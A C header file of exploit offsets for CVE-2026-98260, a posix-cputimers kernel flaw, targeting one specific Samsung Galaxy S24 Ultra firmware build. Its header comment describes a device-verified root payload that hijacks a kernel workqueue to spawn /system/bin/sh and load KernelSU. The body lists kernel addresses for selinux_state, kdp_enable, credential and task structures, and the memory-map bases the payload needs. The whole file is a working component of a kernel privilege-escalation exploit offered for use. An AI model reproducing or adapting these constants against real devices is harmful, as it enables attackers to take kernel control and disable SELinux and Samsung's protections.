/*
 * offsets.h -- per-build constants for the CVE-2026-98260 (posix-cputimers)
 * payload.
 *
 * Device  : Samsung Galaxy S24 Ultra (SM-S9280 / e3q / Snapdragon 8 Gen 3 / CHC)
 * Firmware: S9280ZCU6EZK5 (One UI 9.0 / Android 17)
 * Kernel  : 6.1.162-android14-11-3610365-abS9280ZCU6EZK5
 * Built   : #1 SMP PREEMPT Mon Nov 30 07:33:09 UTC 2026 (clang 17.0.2)
 * Source  : boot.img of SAMFW.COM_SM-S9280_CHC_S9280ZCU6EZK5_fac.zip
 *           (kernel 38,140,416 B, sha256 9e59d07ba943cd4abc2c14be234f5acaadb74176d5978f7456d81d3496753189)
 *
 * Derived from the recovery of the kernel with vmlinux-to-elf (107,609
 * symbols, base 0xffffffc008000000), capstone disassembly of the three
 * kmem_cache_alloc call sites and a BTF parse of the image.  Cross-checked
 * against the EZK1 image (S928U1UES6EZK1, issue #53): every constant below
 * is identical to the S928BXXS6EZK1 / S928U1UES6EZK1 target, i.e. EZK5 is
 * a rebuild with the same layout as EZK1 (three sites +0x1c vs EZIF, task
 * site and all static data symbols unchanged).  Note EZK5 is NOT byte
 * identical to EZK1 (do_timer_create's posix_clocks table base is 0x4d0
 * vs 0x4d8; the payload does not depend on that table offset).
 *
 * 98260 still present: begin_new_exec cleans up after exec_mmap
 * (exec_mmap 0x83aeb78 -> posix_cpu_timers_exit 0x83aebb8 ->
 * exit_itimers 0x83aebc8 -> flush_itimer_signals).
 *
 * Payload/endgame: umhpipe (the verified mrlihx EZK5 "std" build;
 * libtimer_std_ezk5.so, sha256 6759f4ac...).  It links a fake work_struct
 * into system_unbound_wq -> /system/bin/sh + umh_action.sh -> bind-mounted
 * ksud late-load.  Do NOT use the "fake" cred endgame on this build: it
 * zeroes kdp_enable through the linear-map alias (KERNEL_PHYS_LOAD+slide),
 * and on EZK5 (same as EZK1) that store panics while reaping the victim
 * (log stops right after plant "burst hit" at
 * "[+] stage kdp_enable_alias target=0xffffff80299x5f18").  The umhpipe
 * payload additionally validates the kernel physical base read-only from a
 * candidate list before writing anything.
 *
 * Device-verified on SM-S9280 / S9280ZCU6EZK5 (2026-12-28): 98260 umhpipe
 * + KernelSU driver 3.2.5 (official manager v3.2.5, 32525).
 */
#ifndef OFFSETS_H_E3Q_EZK5
#define OFFSETS_H_E3Q_EZK5

/* do_timer_create: bl kmem_cache_alloc @ ...193958 -> return ...19395c (+0xa8) */
#define STATIC_TIMER_SITE        0xffffffc00819395cULL
#define TIMER_SITE_LOW21         0x19395cULL
#define TIMER_ALLOC              0x108ULL   /* sizeof(k_itimer), BTF */

/* cred: kmem_cache_alloc in prepare_creds @ ...0e5320 -> ...0e5324 (+0x20) */
#define CRED_SITE_STATIC         0xffffffc0080e5324ULL
#define CRED_REQ                 0xb0ULL    /* sizeof(cred), BTF */
#define CRED_ALLOC               0xc0ULL    /* HWCACHE_ALIGN */
#define CRED_ALLOC_KDP           0xd0ULL    /* KDP-tracked cred slab */

/* task_struct: kmem_cache_alloc_node in dup_task_struct @ ...0ac278 -> ...0ac27c */
#define TASK_SITE_STATIC         0xffffffc0080ac27cULL
#define TASK_ALLOC_LOW21         0xac27cULL
#define TASK_ALLOC_BYTES         0x12c0ULL  /* sizeof(task_struct), BTF */
#define OFF_TASK_CRED            0x838ULL   /* BTF */
#define OFF_TASK_LOGINUID        0x8f8ULL   /* BTF */

/* kallsyms (link-time) -- identical to EZIF/EZJ1/EZK1 */
#define SELINUX_STATE_STATIC     0xffffffc00a542618ULL
#define PANIC_ON_WARN_STATIC     0xffffffc00a25ac08ULL
#define KDP_ENABLE_STATIC        0xffffffc0097c5f18ULL
#define SYSTEM_UNBOUND_WQ_STATIC 0xffffffc00a25ac60ULL
#define UMH_EXEC_WORK_STATIC     0xffffffc0080d3bfcULL
#define ANON_PIPE_BUF_OPS_STATIC 0xffffffc00922ad50ULL
#define CREDS_FAST_HASH_STATIC   0xffffffc00a5c6d08ULL
#define ROOT_USER_STATIC         0xffffffc00a280ac0ULL
#define INIT_USER_NS_STATIC      0xffffffc00a280830ULL
#define INIT_UCOUNTS_STATIC      0xffffffc00a282298ULL
#define INIT_GROUPS_STATIC       0xffffffc00a281de0ULL

/* BTF-verified structure offsets used by the payload (6.1.162, same as EZIF) */
#define OFF_KITIMER_IT_SIGNAL            0x60ULL
#define OFF_SIGNAL_POSIX_CPUTIMERS       0x120ULL
#define POSIX_CPUTIMER_BASE_STRIDE       0x18ULL
#define POSIX_CPUTIMER_BASE_TQHEAD       0x8ULL
#define POSIX_CPUTIMER_NBASES            3
#define WQ_DFL_PWQ_OFF                   0xb0ULL   /* workqueue_struct.dfl_pwq */
#define PWQ_POOL_OFF                     0x00ULL
#define PWQ_WQ_OFF                       0x08ULL
#define PWQ_WORK_COLOR_OFF               0x10ULL
#define PWQ_NR_IN_FLIGHT_OFF             0x1cULL
#define PWQ_NR_ACTIVE_OFF                0x5cULL
#define PWQ_MAX_ACTIVE_OFF               0x60ULL
#define POOL_WORKLIST_OFF                0x28ULL
#define POOL_NR_WORKERS_OFF              0x38ULL
#define POOL_NR_IDLE_OFF                 0x3cULL
#define PIPE_INFO_BUF_OFF                0xa8ULL
#define PIPE_BUF_FAKE_OFF                0x28ULL
#define STRUCT_PAGE_SIZE                 0x40ULL
#define VMEMMAP_BASE                     0xfffffffe00000000ULL
#define LINEAR_MAP_BASE                  0xffffff7f80000000ULL
#define MEMSTART_ADDR                    0x80000000ULL
#define KERNEL_VA_BASE                   0xffffffc008000000ULL
#define KERNEL_PHYS_LOAD                 0xa8000000ULL

#endif /* OFFSETS_H_E3Q_EZK5 */
